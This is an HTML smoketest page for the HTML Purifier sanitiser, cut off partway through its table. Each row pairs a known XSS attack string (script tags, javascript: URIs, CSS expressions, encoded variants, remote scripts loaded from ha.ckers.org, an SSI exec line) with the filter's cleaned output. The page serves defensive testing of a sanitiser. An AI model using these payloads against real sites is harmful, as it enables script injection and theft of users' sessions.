
<body>
<h1>HTML Purifier XSS Attacks Smoketest</h1>
<p>XSS attacks are from
<p><strong>Caveats:</strong>
<tt>Google.com</tt> has been programatically disallowed, but as you can
see, there are ways of getting around that, so coverage in this area
is not complete. Most XSS broadcasts its presence by spawning an alert dialogue.
The displayed code is not strictly correct, as linebreaks have been forced for
readability. Linewraps have been marked with <tt>»</tt>.  Some tests are
omitted for your convenience. Not all control characters are displayed.</p>

<h2>Test</h2>
<table cellspacing="0" cellpadding="2">
<thead><tr><th>Name</th><th width="30%">Raw</th><th>Output</th><th>Render</th></tr></thead>
<tbody>
    <tr>
        <td>XSS Locator</td>
        <td><pre>';alert(String.fromCharCode( <span class="linebreak">»</span>
88,83,83))//\';alert(String. <span class="linebreak">»</span>
fromCharCode(88,83,83))//&quot;;a <span class="linebreak">»</span>
lert(String.fromCharCode(88, <span class="linebreak">»</span>
83,83))//\&quot;;alert(String.fro <span class="linebreak">»</span>
mCharCode(88,83,83))//--&gt;&lt;/S <span class="linebreak">»</span>
CRIPT&gt;&quot;&gt;'&gt;&lt;SCRIPT&gt;alert(Stri <span class="linebreak">»</span>
ng.fromCharCode(88,83,83))&lt;/ <span class="linebreak">»</span>
SCRIPT&gt;=&amp;{}</pre></td>
                <td><pre>';alert(String.fromCharCode( <span class="linebreak">»</span>
88,83,83))//\';alert(String. <span class="linebreak">»</span>
fromCharCode(88,83,83))//&quot;;a <span class="linebreak">»</span>
lert(String.fromCharCode(88, <span class="linebreak">»</span>
83,83))//\&quot;;alert(String.fro <span class="linebreak">»</span>
mCharCode(88,83,83))//--&amp;gt; <span class="linebreak">»</span>
&quot;&amp;gt;'&amp;gt;=&amp;amp;{}</pre></td>
        <td><div class="scroll">';alert(String.fromCharCode(88,83,83))//\';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//\";alert(String.fromCharCode(88,83,83))//--&gt;"&gt;'&gt;=&amp;{}</div></td>
    </tr>
    <tr class="even">
        <td>XSS Quick Test</td>
        <td><pre>'';!--&quot;&lt;XSS&gt;=&amp;{()}</pre></td>
                <td><pre>'';!--&quot;=&amp;amp;{()}</pre></td>
        <td><div class="scroll">'';!--"=&amp;{()}</div></td>
    </tr>
    <tr>
        <td>SCRIPT w/Alert()</td>
        <td><pre>&lt;SCRIPT&gt;alert('XSS')&lt;/SCRIPT <span class="linebreak">»</span>
&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>SCRIPT w/Source File</td>
        <td><pre>&lt;SCRIPT <span class="linebreak">»</span>
SRC=http://ha.ckers.org/xss. <span class="linebreak">»</span>
js&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>SCRIPT w/Char Code</td>
        <td><pre>&lt;SCRIPT&gt;alert(String.fromCha <span class="linebreak">»</span>
rCode(88,83,83))&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>BASE</td>
        <td><pre>&lt;BASE <span class="linebreak">»</span>
HREF=&quot;javascript:alert('XSS' <span class="linebreak">»</span>
);//&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>BGSOUND</td>
        <td><pre>&lt;BGSOUND <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>BODY background-image</td>
        <td><pre>&lt;BODY <span class="linebreak">»</span>
BACKGROUND=&quot;javascript:alert <span class="linebreak">»</span>
('XSS');&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>BODY ONLOAD</td>
        <td><pre>&lt;BODY ONLOAD=alert('XSS')&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>DIV background-image 1</td>
        <td><pre>&lt;DIV <span class="linebreak">»</span>
STYLE=&quot;background-image: <span class="linebreak">»</span>
url(javascript:alert('XSS')) <span class="linebreak">»</span>
&quot;&gt;</pre></td>
                <td><pre>&lt;div&gt;&lt;/div&gt;</pre></td>
        <td><div class="scroll"><div></div></div></td>
    </tr>
    <tr>
        <td>DIV background-image 2</td>
        <td><pre>&lt;DIV <span class="linebreak">»</span>
STYLE=&quot;background-image: <span class="linebreak">»</span>
url(&amp;#1;javascript:alert('XS <span class="linebreak">»</span>
S'))&quot;&gt;</pre></td>
                <td><pre>&lt;div&gt;&lt;/div&gt;</pre></td>
        <td><div class="scroll"><div></div></div></td>
    </tr>
    <tr class="even">
        <td>DIV expression</td>
        <td><pre>&lt;DIV STYLE=&quot;width: <span class="linebreak">»</span>
expression(alert('XSS'));&quot;&gt;</pre></td>
                <td><pre>&lt;div&gt;&lt;/div&gt;</pre></td>
        <td><div class="scroll"><div></div></div></td>
    </tr>
    <tr>
        <td>FRAME</td>
        <td><pre>&lt;FRAMESET&gt;&lt;FRAME <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&gt;&lt;/FRAMESET&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>IFRAME</td>
        <td><pre>&lt;IFRAME <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&gt;&lt;/IFRAME&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>INPUT Image</td>
        <td><pre>&lt;INPUT TYPE=&quot;IMAGE&quot; <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>IMG w/JavaScript Directive</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>IMG No Quotes/Semicolon</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=javascript:alert('XSS')&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>IMG Dynsrc</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
DYNSRC=&quot;javascript:alert('XS <span class="linebreak">»</span>
S');&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>IMG Lowsrc</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
LOWSRC=&quot;javascript:alert('XS <span class="linebreak">»</span>
S');&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>IMG Embedded commands 1</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;http://www.thesiteyouar <span class="linebreak">»</span>
eon.com/somecommand.php?some <span class="linebreak">»</span>
variables=maliciouscode&quot;&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;http://www.thesiteyouar <span class="linebreak">»</span>
eon.com/somecommand.php?some <span class="linebreak">»</span>
variables=maliciouscode&quot; <span class="linebreak">»</span>
alt=&quot;somecommand.php?somevar <span class="linebreak">»</span>
iables=maliciouscode&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="http://www.thesiteyouareon.com/somecommand.php?somevariables=maliciouscode" alt="somecommand.php?somevariables=maliciouscode" /></div></td>
    </tr>
    <tr>
        <td>IMG STYLE w/expression</td>
        <td><pre>exp/*&lt;XSS <span class="linebreak">»</span>
STYLE='no\xss:noxss(&quot;*//*&quot;); <span class="linebreak">»</span>

xss:&amp;#101;x&amp;#x2F;*XSS*//*/* <span class="linebreak">»</span>
/pression(alert(&quot;XSS&quot;))'&gt;</pre></td>
                <td><pre>exp/*</pre></td>
        <td><div class="scroll">exp/*</div></td>
    </tr>
    <tr class="even">
        <td>List-style-image</td>
        <td><pre>&lt;STYLE&gt;li {list-style-image: <span class="linebreak">»</span>
url(&quot;javascript:alert('XSS') <span class="linebreak">»</span>
&quot;);}&lt;/STYLE&gt;&lt;UL&gt;&lt;LI&gt;XSS</pre></td>
                <td><pre>&lt;ul&gt;&lt;li&gt;XSS&lt;/li&gt;&lt;/ul&gt;</pre></td>
        <td><div class="scroll"><ul><li>XSS</li></ul></div></td>
    </tr>
    <tr>
        <td>IMG w/VBscript</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC='vbscript:msgbox(&quot;XSS&quot;)' <span class="linebreak">»</span>
&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>LAYER</td>
        <td><pre>&lt;LAYER <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/scr <span class="linebreak">»</span>
iptlet.html&quot;&gt;&lt;/LAYER&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Livescript</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&quot;livescript:[code]&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>US-ASCII encoding</td>
        <td><pre>scriptalert(XSS)/script <span class="linebreak">»</span>
</pre></td>
                <td><pre>scriptalert(XSS)/script</pre></td>
        <td><div class="scroll">scriptalert(XSS)/script</div></td>
    </tr>
    <tr>
        <td>META</td>
        <td><pre>&lt;META HTTP-EQUIV=&quot;refresh&quot; <span class="linebreak">»</span>
CONTENT=&quot;0;url=javascript:al <span class="linebreak">»</span>
ert('XSS');&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>META w/data:URL</td>
        <td><pre>&lt;META HTTP-EQUIV=&quot;refresh&quot; <span class="linebreak">»</span>
CONTENT=&quot;0;url=data:text/htm <span class="linebreak">»</span>
l;base64,PHNjcmlwdD5hbGVydCg <span class="linebreak">»</span>
nWFNTJyk8L3NjcmlwdD4K&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>META w/additional URL parameter</td>
        <td><pre>&lt;META HTTP-EQUIV=&quot;refresh&quot; <span class="linebreak">»</span>
CONTENT=&quot;0; <span class="linebreak">»</span>
URL=http://;URL=javascript:a <span class="linebreak">»</span>
lert('XSS');&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Mocha</td>
        <td><pre>&lt;IMG SRC=&quot;mocha:[code]&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>OBJECT</td>
        <td><pre>&lt;OBJECT <span class="linebreak">»</span>
TYPE=&quot;text/x-scriptlet&quot; <span class="linebreak">»</span>
DATA=&quot;http://ha.ckers.org/sc <span class="linebreak">»</span>
riptlet.html&quot;&gt;&lt;/OBJECT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>OBJECT w/Embedded XSS</td>
        <td><pre>&lt;OBJECT <span class="linebreak">»</span>
classid=clsid:ae24fdae-03c6- <span class="linebreak">»</span>
11d1-8b76-0080c744f389&gt;&lt;para <span class="linebreak">»</span>
m name=url <span class="linebreak">»</span>
value=javascript:alert('XSS' <span class="linebreak">»</span>
)&gt;&lt;/OBJECT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Embed Flash</td>
        <td><pre>&lt;EMBED <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.swf&quot; <span class="linebreak">»</span>
AllowScriptAccess=&quot;always&quot;&gt;&lt; <span class="linebreak">»</span>
/EMBED&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>STYLE</td>
        <td><pre>&lt;STYLE <span class="linebreak">»</span>
TYPE=&quot;text/javascript&quot;&gt;alert <span class="linebreak">»</span>
('XSS');&lt;/STYLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>STYLE w/Comment</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
STYLE=&quot;xss:expr/*XSS*/ession <span class="linebreak">»</span>
(alert('XSS'))&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>STYLE w/Anonymous HTML</td>
        <td><pre>&lt;XSS <span class="linebreak">»</span>
STYLE=&quot;xss:expression(alert( <span class="linebreak">»</span>
'XSS'))&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>STYLE w/background-image</td>
        <td><pre>&lt;STYLE&gt;.XSS{background-image <span class="linebreak">»</span>
:url(&quot;javascript:alert('XSS' <span class="linebreak">»</span>
)&quot;);}&lt;/STYLE&gt;&lt;A <span class="linebreak">»</span>
CLASS=XSS&gt;&lt;/A&gt;</pre></td>
                <td><pre>&lt;a class=&quot;XSS&quot;&gt;&lt;/a&gt;</pre></td>
        <td><div class="scroll"><a class="XSS"></a></div></td>
    </tr>
    <tr class="even">
        <td>STYLE w/background</td>
        <td><pre>&lt;STYLE <span class="linebreak">»</span>
type=&quot;text/css&quot;&gt;BODY{backgro <span class="linebreak">»</span>
und:url(&quot;javascript:alert('X <span class="linebreak">»</span>
SS')&quot;)}&lt;/STYLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Stylesheet</td>
        <td><pre>&lt;LINK REL=&quot;stylesheet&quot; <span class="linebreak">»</span>
HREF=&quot;javascript:alert('XSS' <span class="linebreak">»</span>
);&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Remote Stylesheet 1</td>
        <td><pre>&lt;LINK REL=&quot;stylesheet&quot; <span class="linebreak">»</span>
HREF=&quot;http://ha.ckers.org/xs <span class="linebreak">»</span>
s.css&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Remote Stylesheet 2</td>
        <td><pre>&lt;STYLE&gt;@import'http://ha.cke <span class="linebreak">»</span>
rs.org/xss.css';&lt;/STYLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Remote Stylesheet 3</td>
        <td><pre>&lt;META HTTP-EQUIV=&quot;Link&quot; <span class="linebreak">»</span>
Content=&quot;&lt;http://ha.ckers.or <span class="linebreak">»</span>
g/xss.css&gt;; REL=stylesheet&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Remote Stylesheet 4</td>
        <td><pre>&lt;STYLE&gt;BODY{-moz-binding:url <span class="linebreak">»</span>
(&quot;http://ha.ckers.org/xssmoz <span class="linebreak">»</span>
.xml#xss&quot;)}&lt;/STYLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>TABLE</td>
        <td><pre>&lt;TABLE <span class="linebreak">»</span>
BACKGROUND=&quot;javascript:alert <span class="linebreak">»</span>
('XSS')&quot;&gt;&lt;/TABLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>TD</td>
        <td><pre>&lt;TABLE&gt;&lt;TD <span class="linebreak">»</span>
BACKGROUND=&quot;javascript:alert <span class="linebreak">»</span>
('XSS')&quot;&gt;&lt;/TD&gt;&lt;/TABLE&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>XML namespace</td>
        <td><pre>&lt;HTML xmlns:xss&gt;
&lt;?import <span class="linebreak">»</span>
namespace=&quot;xss&quot; <span class="linebreak">»</span>
implementation=&quot;http://ha.ck <span class="linebreak">»</span>
ers.org/xss.htc&quot;&gt;
&lt;xss:xss&gt;X <span class="linebreak">»</span>
SS&lt;/xss:xss&gt;

&lt;/HTML&gt;</pre></td>
                <td><pre>
&amp;lt;?import namespace=&quot;xss&quot; <span class="linebreak">»</span>
implementation=&quot;http://ha.ck <span class="linebreak">»</span>
ers.org/xss.htc&quot;&amp;gt;
XSS</pre></td>
        <td><div class="scroll">
&lt;?import namespace="xss" implementation="http://ha.ckers.org/xss.htc"&gt;
XSS</div></td>
    </tr>
    <tr>
        <td>XML data island w/CDATA</td>
        <td><pre>&lt;XML <span class="linebreak">»</span>
ID=I&gt;&lt;X&gt;&lt;C&gt;&lt;![CDATA[&lt;IMG <span class="linebreak">»</span>
SRC=&quot;javas]]&gt;&lt;![CDATA[cript: <span class="linebreak">»</span>
alert('XSS');&quot;&gt;]]&gt;

&lt;/C&gt;&lt;/X&gt; <span class="linebreak">»</span>
&lt;/xml&gt;&lt;SPAN DATASRC=#I <span class="linebreak">»</span>
DATAFLD=C DATAFORMATAS=HTML&gt;</pre></td>
                <td><pre>&amp;lt;IMG <span class="linebreak">»</span>
SRC=&quot;javascript:alert('XSS') <span class="linebreak">»</span>
;&quot;&amp;gt;

&lt;span&gt;&lt;/span&gt;</pre></td>
        <td><div class="scroll">&lt;IMG SRC="javascript:alert('XSS');"&gt;

<span></span></div></td>
    </tr>
    <tr class="even">
        <td>XML data island w/comment</td>
        <td><pre>&lt;XML ID=&quot;xss&quot;&gt;&lt;I&gt;&lt;B&gt;&lt;IMG <span class="linebreak">»</span>
SRC=&quot;javas&lt;!-- <span class="linebreak">»</span>
--&gt;cript:alert('XSS')&quot;&gt;&lt;/B&gt;&lt; <span class="linebreak">»</span>
/I&gt;&lt;/XML&gt;

&lt;SPAN <span class="linebreak">»</span>
DATASRC=&quot;#xss&quot; DATAFLD=&quot;B&quot; <span class="linebreak">»</span>
DATAFORMATAS=&quot;HTML&quot;&gt;&lt;/SPAN&gt;</pre></td>
                <td><pre>&lt;i&gt;&lt;b&gt;&lt;img src=&quot;javas&quot; <span class="linebreak">»</span>
alt=&quot;javas&amp;lt;!-- <span class="linebreak">»</span>
--&amp;gt;cript:alert('XSS')&quot; <span class="linebreak">»</span>
/&gt;&lt;/b&gt;&lt;/i&gt;&lt;span&gt;&lt;/span&gt;</pre></td>
        <td><div class="scroll"><i><b><img src="javas" alt="javas&lt;!-- --&gt;cript:alert('XSS')" /></b></i><span></span></div></td>
    </tr>
    <tr>
        <td>XML (locally hosted)</td>
        <td><pre>&lt;XML <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
test.xml&quot; ID=I&gt;&lt;/XML&gt;
&lt;SPAN <span class="linebreak">»</span>
DATASRC=#I DATAFLD=C <span class="linebreak">»</span>
DATAFORMATAS=HTML&gt;&lt;/SPAN&gt;</pre></td>
                <td><pre>&lt;span&gt;&lt;/span&gt;</pre></td>
        <td><div class="scroll"><span></span></div></td>
    </tr>
    <tr class="even">
        <td>XML HTML+TIME</td>
        <td><pre>&lt;HTML&gt;&lt;BODY&gt;
&lt;?xml:namespace <span class="linebreak">»</span>
prefix=&quot;t&quot; <span class="linebreak">»</span>
ns=&quot;urn:schemas-microsoft-co <span class="linebreak">»</span>
m:time&quot;&gt;

&lt;?import <span class="linebreak">»</span>
namespace=&quot;t&quot; <span class="linebreak">»</span>
implementation=&quot;#default#tim <span class="linebreak">»</span>
e2&quot;&gt;
&lt;t:set <span class="linebreak">»</span>
attributeName=&quot;innerHTML&quot; <span class="linebreak">»</span>
to=&quot;XSS&lt;SCRIPT <span class="linebreak">»</span>
DEFER&gt;alert('XSS')&lt;/SCRIPT&gt;&quot; <span class="linebreak">»</span>
&gt; &lt;/BODY&gt;&lt;/HTML&gt;</pre></td>
                <td><pre>
&amp;lt;?xml:namespace <span class="linebreak">»</span>
prefix=&quot;t&quot; <span class="linebreak">»</span>
ns=&quot;urn:schemas-microsoft-co <span class="linebreak">»</span>
m:time&quot;&amp;gt;

&amp;lt;?import <span class="linebreak">»</span>
namespace=&quot;t&quot; <span class="linebreak">»</span>
implementation=&quot;#default#tim <span class="linebreak">»</span>
e2&quot;&amp;gt;
</pre></td>
        <td><div class="scroll">
&lt;?xml:namespace prefix="t" ns="urn:schemas-microsoft-com:time"&gt;

&lt;?import namespace="t" implementation="#default#time2"&gt;
</div></td>
    </tr>
    <tr>
        <td>Commented-out Block</td>
        <td><pre>&lt;!--[if gte IE <span class="linebreak">»</span>
4]&gt;
&lt;SCRIPT&gt;alert('XSS');&lt;/S <span class="linebreak">»</span>
CRIPT&gt;
&lt;![endif]--&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Cookie Manipulation</td>
        <td><pre>&lt;META <span class="linebreak">»</span>
HTTP-EQUIV=&quot;Set-Cookie&quot; <span class="linebreak">»</span>
Content=&quot;USERID=&lt;SCRIPT&gt;aler <span class="linebreak">»</span>
t('XSS')&lt;/SCRIPT&gt;&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Local .htc file</td>
        <td><pre>&lt;XSS STYLE=&quot;behavior: <span class="linebreak">»</span>
url(http://ha.ckers.org/xss. <span class="linebreak">»</span>
htc);&quot;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Rename .js to .jpg</td>
        <td><pre>&lt;SCRIPT <span class="linebreak">»</span>
SRC=&quot;http://ha.ckers.org/xss <span class="linebreak">»</span>
.jpg&quot;&gt;&lt;/SCRIPT&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>SSI</td>
        <td><pre>&lt;!--#exec cmd=&quot;/bin/echo <span class="linebreak">»</span>
'&lt;SCRIPT SRC'&quot;--&gt;&lt;!--#exec <span class="linebreak">»</span>
cmd=&quot;/bin/echo <span class="linebreak">»</span>
'=http://ha.ckers.org/xss.js <span class="linebreak">»</span>
&gt;&lt;/SCRIPT&gt;'&quot;--&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>PHP</td>
        <td><pre>&lt;? <span class="linebreak">»</span>
echo('&lt;SCR)';
echo('IPT&gt;aler <span class="linebreak">»</span>
t(&quot;XSS&quot;)&lt;/SCRIPT&gt;'); ?&gt;</pre></td>
                <td><pre>&amp;lt;? echo('alert(&quot;XSS&quot;)'); <span class="linebreak">»</span>
?&amp;gt;</pre></td>
        <td><div class="scroll">&lt;? echo('alert("XSS")'); ?&gt;</div></td>
    </tr>
    <tr>
        <td>JavaScript Includes</td>
        <td><pre>&lt;BR SIZE=&quot;&amp;{alert('XSS')}&quot;&gt;</pre></td>
                <td><pre>&lt;br /&gt;</pre></td>
        <td><div class="scroll"><br /></div></td>
    </tr>
    <tr class="even">
        <td>Character Encoding Example</td>
        <td><pre>&lt;
%3C
&amp;lt
&amp;lt;
&amp;LT
&amp;LT;
&amp;#60 <span class="linebreak">»</span>

&amp;#060
&amp;#0060

&amp;#00060
&amp;#000 <span class="linebreak">»</span>
060
&amp;#0000060
&amp;#60;
&amp;#060;
&amp; <span class="linebreak">»</span>
#0060;
&amp;#00060;
&amp;#000060;
&amp;# <span class="linebreak">»</span>
0000060;
&amp;#x3c
&amp;#x03c
&amp;#x003 <span class="linebreak">»</span>
c
&amp;#x0003c
&amp;#x00003c
&amp;#x0000 <span class="linebreak">»</span>
03c
&amp;#x3c;
&amp;#x03c;

&amp;#x003c; <span class="linebreak">»</span>

&amp;#x0003c;
&amp;#x00003c;
&amp;#x000 <span class="linebreak">»</span>
003c;
&amp;#X3c
&amp;#X03c
&amp;#X003c
&amp; <span class="linebreak">»</span>
#X0003c
&amp;#X00003c
&amp;#X000003c <span class="linebreak">»</span>

&amp;#X3c;
&amp;#X03c;
&amp;#X003c;
&amp;#X <span class="linebreak">»</span>
0003c;
&amp;#X00003c;
&amp;#X000003c <span class="linebreak">»</span>
;
&amp;#x3C

&amp;#x03C
&amp;#x003C
&amp;#x0 <span class="linebreak">»</span>
003C
&amp;#x00003C
&amp;#x000003C
&amp;# <span class="linebreak">»</span>
x3C;
&amp;#x03C;
&amp;#x003C;
&amp;#x000 <span class="linebreak">»</span>
3C;
&amp;#x00003C;
&amp;#x000003C;
&amp; <span class="linebreak">»</span>
#X3C
&amp;#X03C
&amp;#X003C
&amp;#X0003C <span class="linebreak">»</span>

&amp;#X00003C
&amp;#X000003C

&amp;#X3C <span class="linebreak">»</span>
;
&amp;#X03C;
&amp;#X003C;
&amp;#X0003C; <span class="linebreak">»</span>

&amp;#X00003C;
&amp;#X000003C;
\x3c <span class="linebreak">»</span>

\x3C
\u003c
\u003C</pre></td>
                <td><pre>&amp;lt;
%3C
&amp;amp;lt
&amp;lt;
&amp;amp;L <span class="linebreak">»</span>
T
&amp;amp;LT;
&amp;lt;
&amp;lt;
&amp;lt;

&amp; <span class="linebreak">»</span>
lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt; <span class="linebreak">»</span>

&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;l <span class="linebreak">»</span>
t;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
 <span class="linebreak">»</span>

&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;l <span class="linebreak">»</span>
t;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
 <span class="linebreak">»</span>
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt <span class="linebreak">»</span>
;

&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
 <span class="linebreak">»</span>
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt <span class="linebreak">»</span>
;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp; <span class="linebreak">»</span>
lt;

&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt;
&amp;lt <span class="linebreak">»</span>
;
&amp;lt;
\x3c
\x3C
\u003c
\u00 <span class="linebreak">»</span>
3C</pre></td>
        <td><div class="scroll">&lt;
%3C
&amp;lt
&lt;
&amp;LT
&amp;LT;
&lt;
&lt;
&lt;

&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;

&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;

&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
&lt;

&lt;
&lt;
&lt;
&lt;
&lt;
&lt;
\x3c
\x3C
\u003c
\u003C</div></td>
    </tr>
    <tr>
        <td>Case Insensitive</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=JaVaScRiPt:alert('XSS')&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>HTML Entities</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=javascript:alert(&amp;quot;X <span class="linebreak">»</span>
SS&amp;quot;)&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>Grave Accents</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=`javascript:alert(&quot;RSnak <span class="linebreak">»</span>
e says, 'XSS'&quot;)`&gt;</pre></td>
                <td><pre>&lt;img <span class="linebreak">»</span>
src=&quot;%60javascript%3Aalert(&quot; <span class="linebreak">»</span>
alt=&quot;`javascript:alert(&amp;quot <span class="linebreak">»</span>
;RSnake&quot; /&gt;</pre></td>
        <td><div class="scroll"><img src="%60javascript%3Aalert(" alt="`javascript:alert(&quot;RSnake" /></div></td>
    </tr>
    <tr class="even">
        <td>Image w/CharCode</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=javascript:alert(String. <span class="linebreak">»</span>
fromCharCode(88,83,83))&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr>
        <td>UTF-8 Unicode Encoding</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
SRC=&amp;#106;&amp;#97;&amp;#118;&amp;#97;&amp;# <span class="linebreak">»</span>
115;&amp;#99;&amp;#114;&amp;#105;&amp;#112;&amp; <span class="linebreak">»</span>
#116;&amp;#58;&amp;#97;&amp;#108;&amp;#101;&amp; <span class="linebreak">»</span>
#114;&amp;#116;&amp;#40;&amp;#39;&amp;#88;&amp;# <span class="linebreak">»</span>
83;&amp;#83;&amp;#39;&amp;#41;&gt;</pre></td>
                <td><pre></pre></td>
        <td><div class="scroll"></div></td>
    </tr>
    <tr class="even">
        <td>Long UTF-8 Unicode w/out Semicolons</td>
        <td><pre>&lt;IMG <span class="linebreak">»</span>
